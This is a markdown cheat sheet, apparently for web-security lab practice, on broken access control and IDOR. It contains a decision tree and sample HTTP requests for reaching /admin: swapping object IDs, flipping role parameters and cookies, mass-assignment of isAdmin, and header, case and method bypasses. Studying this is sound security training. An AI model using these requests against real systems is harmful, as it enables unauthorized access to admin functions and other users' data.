# Broken Access Control / IDOR

[← Back to index](../README.md) · Stage 2 (reach `/admin`)

The most common path to `/admin` — the check guarding a function or object is shallow or missing.

> **The one rule:** Access-control bugs are found by *asking for things you shouldn't have*, not clever payloads. **Enumerate** privileged functions & object IDs → **request** them as a low-priv user → if blocked, **tamper** the role/ID/URL/method the check relies on.

## Decision tree

```mermaid
flowchart TD
  A["Goal: admin function or another user's data"] --> B{"What kind?"}
  B -->|admin-only function| V["Vertical: reach /admin"]
  B -->|another user's object| H["Horizontal: IDOR"]
  V --> C{"How is it gated?"}
  C -->|just hidden| DIR["Request it directly"]
  C -->|role in request| ROLE["Flip role/isAdmin"]
  C -->|URL-match check| URLT["Case / path / header trick"]
  C -->|method check| METH["Change POST to GET"]
  H --> ID["Swap id to victim / administrator"]
  DIR --> WIN["Admin reached"]
  ROLE --> WIN
  URLT --> WIN
  METH --> WIN
  ID --> WIN
```

## 1. Vertical — reach admin functions

```http
GET /admin                         # unprotected functionality (find it in JS / robots.txt)
POST /admin/delete-user            # endpoint doesn't re-check the role
username=carlos
```

## 2. Horizontal — IDOR

```http
GET /my-account?id=administrator
GET /api/orders/1337               # increment / swap; GUIDs may leak elsewhere
```

## 3. Parameter / role tampering

```text
roleid=2 -> roleid=1
Cookie: Admin=false -> Admin=true
{"username":"me","isAdmin":true}   # registration / update (mass assignment)
```

## 4. URL-match & method bypasses

```http
GET /ADMIN            # case
GET /admin/           # trailing slash
X-Original-URL: /admin
X-Rewrite-URL: /admin
# method: POST -> GET on the restricted action; complete only the unprotected step
```

## Troubleshooting

- **403 on /admin** → case, trailing slash, `X-Original-URL`, method swap.
- **Role flip ignored** → role is server-side; look for it in a JWT/cookie instead.
- **IDOR returns nothing** → ID may be a GUID; hunt for it leaking in another feature.
- **Referer-based check** → some admin sub-pages trust the Referer; forge it.
- **Works but not admin** → you have horizontal access only; find the vertical step.
